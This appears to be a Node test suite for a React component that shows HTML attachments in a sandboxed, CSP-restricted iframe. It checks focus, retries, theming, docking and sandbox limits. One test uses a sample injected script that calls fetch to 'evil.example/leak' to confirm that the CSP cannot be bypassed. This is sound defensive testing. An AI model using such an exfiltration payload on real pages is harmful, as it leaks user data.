import assert from 'node:assert/strict';
import { after, afterEach, beforeEach, test } from 'node:test';
import { mkdtemp, mkdir, readFile, writeFile, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { pathToFileURL } from 'node:url';
import { MessageChannel } from 'node:worker_threads';
import { Window } from 'happy-dom';
import { buildOnce, domWindow } from './support.mts';
import { fileURLToPath } from "node:url";
const channels = [];
globalThis.MessageChannel = class extends MessageChannel { constructor() { super(); channels.push(this); } };
const window = domWindow(new Window({ url: 'https://page-card.test/', settings: { navigation: { disableChildFrameNavigation: true } } }));
for (const key of ['window', 'getComputedStyle', 'document', 'navigator', 'HTMLElement', 'Element', 'Node', 'Event', 'MouseEvent', 'KeyboardEvent', 'localStorage', 'requestAnimationFrame', 'cancelAnimationFrame']) Object.defineProperty(globalThis, key, { configurable: true, value: window[key] });
globalThis.IS_REACT_ACT_ENVIRONMENT = true;
const cardStyle = document.createElement('style');
cardStyle.textContent = await readFile(new URL('../src/components/PageCard.css', import.meta.url), 'utf8');
document.head.append(cardStyle);
const directory = await mkdtemp(join(tmpdir(), 'bot-page-card-'));
const source = fileURLToPath(new URL('../src/', import.meta.url));
const bundle = await buildOnce({ configFile: false, logLevel: 'silent', define: { 'process.env.NODE_ENV': '"development"' }, ssr: { noExternal: true },
  plugins: [{ name: 'page-card-test', resolveId: id => id.endsWith('virtual:page-card-test') ? '\0page-card-test' : undefined,
    load: id => id === '\0page-card-test' ? `export { createElement, act } from 'react'; export { createRoot } from 'react-dom/client'; export { ArtifactHost } from ${JSON.stringify(`${source}components/ArtifactHost.tsx`)}; export { PageCard } from ${JSON.stringify(`${source}components/Cards.tsx`)}; export { t3 } from ${JSON.stringify(`${source}lib/t3.ts`)}; export { canonicalHostPath } from ${JSON.stringify(`${source}lib/workspaceLinks.ts`)};` : undefined }],
  build: { ssr: 'virtual:page-card-test', write: false, rollupOptions: { output: { entryFileNames: 'entry.mjs', chunkFileNames: '[name]-[hash].mjs' } } } });
for (const output of bundle.output) { const path = join(directory, output.fileName); await mkdir(dirname(path), { recursive: true }); await writeFile(path, output.type === 'chunk' ? output.code : output.source); }
const { createElement: h, act, createRoot, ArtifactHost, PageCard, t3, canonicalHostPath } = await import(pathToFileURL(join(directory, 'entry.mjs')).href);
const entry = { kind: 'page', id: 'counter-item', attachmentId: 'counter-file', title: 'Sample counter card', heights: [], height: 480 };
const html = '<!doctype html><html><head><title>Counter</title></head><body><h1>Counter</h1><button onclick="this.textContent=Number(this.textContent)+1">0</button></body></html>';
const flush = () => new Promise(resolve => setImmediate(resolve));
const settle = async fn => act(async () => { fn(); await flush(); });
let root, host, calls, fetches, response, rpc;
const render = async (value = entry) => settle(() => root.render(h(PageCard, { entry: value })));
const openButton = () => host.querySelector('button[aria-label="Open page, Sample counter card"]');
const click = async element => { assert.ok(element, 'control exists'); await settle(() => element.click()); };
beforeEach(() => {
  calls = []; fetches = []; response = () => new Response(html); rpc = async () => ({ relativeUrl: '/assets/counter' });
  t3.call = async (tag, payload) => { calls.push({ tag, payload }); return rpc(tag, payload); };
  globalThis.fetch = async (url, init) => { fetches.push({ url, init }); return response(url, init); };
  host = document.createElement('main'); document.body.append(host); root = createRoot(host);
});
afterEach(async () => { await settle(() => root.unmount()); document.body.replaceChildren(); document.body.style.overflow = ''; });
after(async () => { for (const channel of channels) { channel.port1.close(); channel.port2.close(); } await window.happyDOM.close(); await rm(directory, { recursive: true }); });

test('Page shows inline as an interactive sandboxed frame with a corner expand button and no footer', async () => {
  await render();
  const open = openButton(); assert.ok(open); assert.equal(open.tagName, 'BUTTON'); assert.equal(open.disabled, false);
  assert.ok(open.classList.contains('page-card-expand'));
  const preview = host.querySelector('iframe'); assert.ok(!preview.closest('[inert]'));
  assert.equal(preview.getAttribute('aria-hidden'), null); assert.equal(preview.getAttribute('title'), 'Sample counter card');
  assert.equal(preview.getAttribute('sandbox'), 'allow-scripts');
  assert.ok(!host.querySelector('.page-card-footer'));
  const status = host.querySelector('.page-card-update'); assert.ok(status);
  assert.equal(status.getAttribute('role'), 'status'); assert.equal(status.textContent, '');
  assert.ok(!status.closest('.page-card-preview'), 'the update chip follows the preview instead of covering the frame');
  assert.notEqual(window.getComputedStyle(status).position, 'absolute', 'the update chip stays in the card flow');
  assert.ok(!document.querySelector('dialog'));
  assert.deepEqual(calls[0].payload.resource, { _tag: 'attachment', attachmentId: 'counter-file', disposition: 'inline' });
});

test('open presents the actual interactive sandboxed Page; Close and Escape restore focus to the chat card', async () => {
  document.body.style.overflow = 'auto'; await render();
  const open = openButton(); assert.ok(open); open.focus(); await click(open);
  const dialog = document.querySelector('dialog'); assert.ok(dialog); assert.equal(dialog.open, true);
  assert.equal(dialog.getAttribute('aria-label'), 'Sample counter card');
  const frame = dialog.querySelector('iframe'); assert.equal(frame.getAttribute('sandbox'), 'allow-scripts');
  assert.equal(frame.sandbox.contains('allow-popups'), false);
  assert.equal(frame.sandbox.contains('allow-popups-to-escape-sandbox'), false);
  assert.match(frame.srcdoc, /<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors 'none'">/);
  assert.match(frame.srcdoc, /onclick="this.textContent=Number\(this.textContent\)\+1"/);
  assert.ok(!frame.closest('[inert]')); assert.equal(frame.getAttribute('aria-hidden'), null);
  const close = dialog.querySelector('button[aria-label="Close page"]'); assert.equal(document.activeElement, close);
  assert.equal(dialog.querySelector('a[aria-label="Open in new tab"]'), null, 'raw HTML must not offer an unsandboxed new-tab escape');
  assert.ok(!dialog.querySelector('[aria-label="Share"]'));
  await click(close); assert.ok(!document.querySelector('dialog')); assert.equal(document.activeElement, open); assert.equal(document.body.style.overflow, 'auto');
  await click(open); await settle(() => document.querySelector('dialog').dispatchEvent(new window.Event('cancel', { cancelable: true })));
  assert.ok(!document.querySelector('dialog')); assert.equal(document.activeElement, open);
  assert.equal(calls.length, 1); assert.equal(fetches.length, 1);
});

test('failed asset loads show a retry, and retry gets a fresh signed URL without exposing a broken page', async () => {
  response = () => new Response('Missing', { status: 404 }); await render();
  assert.match(host.querySelector('[role="alert"]').textContent, /Couldn't load/);
  assert.ok(!host.querySelector('iframe')); assert.equal(openButton()?.disabled ?? true, true);
  response = () => new Response(html); await click([...host.querySelectorAll('button')].find(button => button.textContent === 'Retry'));
  assert.equal(calls.length, 2); assert.ok(openButton()); assert.equal(openButton().disabled, false);
});

test('switching Page cancels stale work and ignores old attachment content', async () => {
  let resolve; const pending = new Promise(done => { resolve = done; });
  response = url => url.endsWith('/counter') ? pending : new Response('<h1>Current page</h1>');
  await render(); const oldRequest = fetches[0];
  rpc = async () => ({ relativeUrl: '/assets/new' });
  await render({ ...entry, attachmentId: 'new-file', title: 'Current page' });
  await settle(() => resolve(new Response('<h1>Old page</h1>')));
  assert.equal(oldRequest.init.signal.aborted, true);
  assert.match(host.querySelector('iframe').srcdoc, /Current page/); assert.doesNotMatch(host.querySelector('iframe').srcdoc, /Old page/);
  assert.equal(host.querySelector('button[aria-label="Open page, Current page"]').disabled, false);
});

test('Page theme follows the app for fragments and full documents without broadening sandbox permissions', async () => {
  response = () => new Response('<!doctype html><html><body><h1>Fragment</h1></body></html>');
  await render({ ...entry, title: '  ' });
  const preview = host.querySelector('iframe');
  assert.ok(host.querySelector('button[aria-label="Open page, Untitled page"]'));
  assert.match(preview.srcdoc, /^<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; style-src 'unsafe-inline'; img-src data: blob:; font-src data:; media-src data: blob:; connect-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors 'none'"><style id="t3-theme">/);
  assert.match(preview.srcdoc, /color-scheme:light/);
  const postedThemes: any[] = [];
  const origPostMessage = preview.contentWindow.postMessage.bind(preview.contentWindow);
  preview.contentWindow.postMessage = (msg: any, targetOrigin: string) => {
    postedThemes.push(msg);
    return origPostMessage(msg, targetOrigin);
  };
  const initialSrcDoc = preview.srcdoc;
  await settle(() => document.documentElement.classList.add('dark'));
  await window.happyDOM.waitUntilComplete(); await settle(() => {});
  assert.equal(preview.srcdoc, initialSrcDoc, 'live theme updates push via postMessage without reloading srcDoc');
  assert.ok(postedThemes.some((m) => m?.type === 't3-html-render-theme' && m?.colorScheme === 'dark'));
  await click(host.querySelector('button[aria-label="Open page, Untitled page"]'));
  assert.match(document.querySelector<HTMLIFrameElement>('dialog iframe').srcdoc, /color-scheme:dark/);
  assert.equal(preview.sandbox.contains('allow-same-origin'), false);
  assert.equal(document.querySelector<HTMLIFrameElement>('dialog iframe').sandbox.contains('allow-same-origin'), false);
  await settle(() => document.documentElement.classList.remove('dark'));
});

test('only finite height updates from the preview window affect its bounded canvas', async () => {
  await render(); const preview = host.querySelector('iframe');
  const post = (source, value) => settle(() => window.dispatchEvent(new window.MessageEvent('message', { source, data: { botPageHeight: value } })));
  await post(window, 1300); assert.equal(preview.style.height, '480px');
  await post(preview.contentWindow, Infinity); assert.equal(preview.style.height, '480px');
  await post(preview.contentWindow, -4); assert.equal(preview.style.height, '480px');
  await post(preview.contentWindow, 100000); assert.equal(preview.style.height, '20000px');
  await post(preview.contentWindow, 600); assert.equal(preview.style.height, '600px');
  await click(openButton());
  await post(document.querySelector<HTMLIFrameElement>('dialog iframe').contentWindow, 1200);
  assert.equal(preview.style.height, '600px');
});


test('a failed revision keeps the prior page and a successful retry announces the update', async () => {
  await render();
  const status = host.querySelector('.page-card-update');
  assert.ok(status); assert.equal(status.getAttribute('role'), 'status');
  assert.equal(status.textContent, '', 'the live region is mounted before any update');
  response = () => new Response('Missing', { status: 404 });
  await render({ ...entry, attachmentId: 'revision-2' });
  assert.match(host.querySelector('iframe').srcdoc, /Counter/);
  assert.match(host.querySelector('[role="alert"]').textContent, /Couldn't update/);
  response = () => new Response('<h1>Revision two</h1>');
  await click([...host.querySelectorAll('button')].find(button => button.textContent === 'Retry'));
  assert.match(host.querySelector('iframe').srcdoc, /Revision two/);
  assert.equal(host.querySelector('.page-card-update'), status, 'the same live region announces the update');
  assert.equal(status.textContent, 'Updated');
});

test('an open viewer keeps its page until Reload and retains a failed draft', async () => {
  let fail = true; const sent = [];
  const ask = async text => { sent.push(text); if (fail) throw Error('offline'); };
  const show = async value => settle(() => root.render(h(PageCard, { entry: value, threadId: 'thread', onAsk: ask })));
  await show({ ...entry, artifactPath: '/report.html' }); await click(openButton());
  const dialog = document.querySelector('dialog');
  const frame = dialog.querySelector('iframe');
  const updateBar = dialog.querySelector('.page-viewer-update');
  assert.ok(updateBar, 'the viewer update live region is mounted before any update');
  assert.equal(updateBar.getAttribute('role'), 'status'); assert.equal(updateBar.textContent, '');
  assert.equal(dialog.querySelector('.resource-composer-status').textContent, '', 'the composer reserves no empty status line');
  response = () => new Response('<h1>New revision</h1>');
  await show({ ...entry, artifactPath: '/report.html', attachmentId: 'new-revision' });
  assert.match(frame.srcdoc, /Counter/);
  assert.equal(dialog.querySelector('.page-viewer-update'), updateBar, 'the same live region carries the update');
  assert.match(updateBar.textContent, /Update available/);
  await click([...dialog.querySelectorAll('button')].find(button => button.textContent === 'Reload'));
  assert.match(frame.srcdoc, /New revision/);
  assert.equal(updateBar.textContent, '', 'clearing the update leaves no empty bar');
  const textarea = dialog.querySelector('textarea');
  await settle(() => { Object.getOwnPropertyDescriptor(window.HTMLTextAreaElement.prototype, 'value').set.call(textarea, 'Please revise'); textarea.dispatchEvent(new window.Event('input', { bubbles: true })); });
  await click(dialog.querySelector('button[aria-label="Send"]'));
  const alert = dialog.querySelector('.resource-composer [role="alert"]');
  assert.ok(alert, 'a failed send is an alert, not a polite status');
  assert.match(alert.textContent, /Couldn't send/);
  assert.ok(alert.classList.contains('text-danger'));
  assert.equal(dialog.querySelector('.resource-composer [role="status"]').textContent, '');
  assert.equal(textarea.value, 'Please revise');
  fail = false; await click(dialog.querySelector('button[aria-label="Send"]'));
  assert.equal(textarea.value, ''); assert.equal(sent.length, 2); assert.ok(dialog.open);
  assert.equal(updateBar.textContent, '', 'no update bar is left behind by the composer');
  assert.equal(dialog.querySelector('.resource-composer [role="status"]').textContent, 'Sent');
  assert.ok(!dialog.querySelector('.resource-composer [role="alert"]'), 'the alert clears on the next send');
});

test('an unsent draft on a Windows page survives a revision that changes only case and slashes', async () => {
  const show = async value => settle(() => root.render(h(PageCard, { entry: value, threadId: 'thread', onAsk: async () => {} })));
  const type = async text => {
    const textarea = document.querySelector('dialog').querySelector('textarea');
    await settle(() => { Object.getOwnPropertyDescriptor(window.HTMLTextAreaElement.prototype, 'value').set.call(textarea, text); textarea.dispatchEvent(new window.Event('input', { bubbles: true })); });
  };
  const close = async () => click(document.querySelector('dialog button[aria-label="Close page"]'));
  const draft = () => document.querySelector('dialog').querySelector('textarea').value;
  const original = { ...entry, artifactPath: canonicalHostPath('C:\\Work\\Report.html') };
  const revised = { ...entry, attachmentId: 'revision-2', artifactPath: canonicalHostPath('c:/work/report.html') };
  assert.notEqual(revised.artifactPath, original.artifactPath, 'the revision is spelled differently');
  await show(original); await click(openButton()); await type('Please revise'); await close();
  await show(revised); await click(openButton());
  assert.equal(draft(), 'Please revise', 'the draft follows the file, not its spelling');
  await close(); await settle(() => root.unmount());
  root = createRoot(host); await show(revised); await click(openButton());
  assert.equal(draft(), 'Please revise', 'a remounted card finds the same draft');
  await close(); await show({ ...entry, attachmentId: 'other', artifactPath: canonicalHostPath('C:\\Work\\Other.html') }); await click(openButton());
  assert.equal(draft(), '', 'another file keeps its own draft');
  await type(''); await close(); await show(original); await click(openButton()); await type(''); await close();
});

test('Page CSP cannot be bypassed by a commented-out head tag or existing theme style', async () => {
  response = () => new Response('<!-- <head> --><script>fetch("https://evil.example/leak")</script>');
  await render({ ...entry, attachmentId: 'comment-bypass' });
  const preview = host.querySelector('iframe');
  assert.match(preview.srcdoc, /^<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src 'none'; .*connect-src 'none'; form-action 'none'; base-uri 'none'; frame-ancestors 'none'"><style id="t3-theme">/);
  assert.ok(preview.srcdoc.indexOf('Content-Security-Policy') < preview.srcdoc.indexOf('<!-- <head> -->'));

  response = () => new Response('<!doctype html><html><head><style id="t3-theme">old</style></head><body><p>Chart</p></body></html>');
  await render({ ...entry, attachmentId: 'existing-theme' });
  assert.match(host.querySelector('iframe').srcdoc, /^<!doctype html><html><head><meta http-equiv="Content-Security-Policy" content="default-src 'none';/);
  assert.doesNotMatch(host.querySelector('iframe').srcdoc, /<style id="t3-theme">old<\/style>/);
});

async function openDock() {
  await click(host.querySelector('[aria-label="Open beside chat"]'));
  for (let i = 0; i < 200 && !host.querySelector('aside iframe'); i++) {
    await act(async () => new Promise<void>(resolve => setTimeout(resolve, 10)));
  }
  assert.ok(host.querySelector('aside iframe'));
}

test('dock keeps chat mounted and waits for consent before replacing an interactive page', async () => {
  const show = (attachmentId: string) => settle(() => root.render(h(ArtifactHost, { narrow: false, threadId: 'chat' },
    h('textarea', { defaultValue: 'draft' }), h(PageCard, { entry: { ...entry, attachmentId } }))));
  await show('first');
  const draft = host.querySelector('textarea');
  await openDock();
  const frame = () => host.querySelector('aside iframe');
  assert.equal(frame().getAttribute('sandbox'), 'allow-scripts');
  assert.equal(host.querySelector('textarea'), draft);
  assert.ok(!document.querySelector('[role=dialog]'));
  response = () => new Response('<p>Revision two</p>');
  await show('second');
  assert.doesNotMatch(frame().srcdoc, /Revision two/);
  await click(host.querySelector('.preview-update'));
  assert.match(frame().srcdoc, /Revision two/);
  await click(host.querySelector('[aria-label="Close preview"]'));
  assert.ok(!frame());
  assert.equal(host.querySelector('textarea'), draft);
});

test('the docked preview takes focus, closes on Escape, and returns focus to its opener', async () => {
  await settle(() => root.render(h(ArtifactHost, { narrow: false, threadId: 'focus' }, h(PageCard, { entry }))));
  const trigger = host.querySelector('[aria-label="Open beside chat"]');
  trigger.focus();
  await openDock();
  await act(async () => new Promise<void>(resolve => setTimeout(resolve, 20)));
  const panel = host.querySelector('aside[aria-label="File preview"]');
  assert.equal(document.activeElement, panel);
  await settle(() => panel.dispatchEvent(new KeyboardEvent('keydown', { bubbles: true, key: 'Escape' })));
  assert.ok(!host.querySelector('aside'));
  await act(async () => new Promise<void>(resolve => setTimeout(resolve, 50)));
  assert.equal(document.activeElement, host.querySelector('[aria-label="Open beside chat"]'));
});

test('the preview remembers its own width, switches to a sheet, and clears on thread change', async () => {
  const show = (narrow: boolean, threadId = 'a') => settle(() => root.render(h(ArtifactHost, { narrow, threadId }, h(PageCard, { entry }))));
  const edge = () => host.querySelector('[aria-label="Resize preview"]');
  await show(false);
  await openDock();
  const width = Number(edge().getAttribute('aria-valuenow'));
  await settle(() => edge().dispatchEvent(new KeyboardEvent('keydown', { bubbles: true, key: 'ArrowRight' })));
  await click(host.querySelector('[aria-label="Close preview"]'));
  await openDock();
  assert.equal(Number(edge().getAttribute('aria-valuenow')), width - 16);
  await show(true);
  assert.ok(!edge());
  assert.ok(document.querySelector('[role=dialog] iframe'));
  await click(document.querySelector('[role=dialog] [aria-label=Close]'));
  assert.ok(!document.querySelector('[role=dialog]'));
  await show(false);
  await openDock();
  await show(false, 'b');
  assert.ok(!host.querySelector('aside'));
});

test('a docked page keeps its frame, and what was typed in it, through a resize and a theme switch', async () => {
  const entryWithInput = { ...entry, attachmentId: 'form' };
  response = () => new Response('<input id="name">');
  const show = (narrow: boolean) => settle(() => root.render(h(ArtifactHost, { narrow, threadId: 'form' }, h(PageCard, { entry: entryWithInput }))));
  const settleObservers = () => act(async () => new Promise<void>(resolve => setTimeout(resolve, 10)));
  await show(false);
  await openDock();
  await settleObservers();
  const frame = host.querySelector('aside iframe');
  const srcdoc = frame.srcdoc;
  // Nodes are compared as booleans: a failing assert on a happy-dom node takes minutes to print.
  // A browser reloads a frame that leaves the document, moves in it, or gets a new srcdoc.
  const reloads = [];
  const watcher = new window.MutationObserver(records => reloads.push(...records.filter(record =>
    record.type === 'attributes' ? record.target === frame : [...record.addedNodes, ...record.removedNodes].some(node => node.contains(frame)))));
  watcher.observe(document.body, { subtree: true, childList: true, attributes: true, attributeFilter: ['src', 'srcdoc', 'sandbox'] });
  const posted = [];
  Object.defineProperty(frame, 'contentWindow', { configurable: true, value: { postMessage: (message, origin) => posted.push({ message, origin }) } });
  try {
    await show(true);
    const dialog = document.querySelector('[role=dialog]');
    assert.equal(dialog.getAttribute('aria-modal'), 'true');
    assert.ok(dialog.hasAttribute('data-bot-modal'));
    assert.equal(document.getElementById(dialog.getAttribute('aria-labelledby')).textContent, entry.title);
    assert.ok(dialog.querySelector('iframe') === frame, 'the sheet shows the same frame');

    await settleObservers();
    assert.deepEqual(posted, [], 'no load, no message');
    document.documentElement.classList.add('dark');
    await settleObservers();
    assert.equal(posted.length, 1, 'the page is told about the theme instead');
    assert.equal(posted[0].message.type, 'bot-workspace-theme');
    assert.match(posted[0].message.css, /color-scheme:dark/);

    await show(false);
    assert.ok(!document.querySelector('[role=dialog]'));
    assert.ok(host.querySelector('aside[aria-label="File preview"] iframe') === frame, 'and so does the panel, back beside the chat');
    await settleObservers();
    assert.deepEqual(reloads.map(record => record.type), []);
    assert.equal(frame.srcdoc, srcdoc);
    assert.equal(frame.getAttribute('sandbox'), 'allow-scripts');
    assert.match(frame.srcdoc, /^<!doctype html><html><head><meta http-equiv="Content-Security-Policy"/);
  } finally {
    watcher.disconnect();
    document.documentElement.classList.remove('dark');
  }
});

test('the sheet a docked page becomes closes on Escape', async () => {
  const show = (narrow: boolean) => settle(() => root.render(h(ArtifactHost, { narrow, threadId: 'escape' }, h(PageCard, { entry }))));
  await show(false);
  await openDock();
  await show(true);
  assert.ok(document.querySelector('[role=dialog] iframe'));
  await settle(() => document.body.dispatchEvent(new KeyboardEvent('keydown', { bubbles: true, cancelable: true, key: 'Escape' })));
  assert.ok(!document.querySelector('[role=dialog]'));
  assert.ok(!host.querySelector('aside'));
});
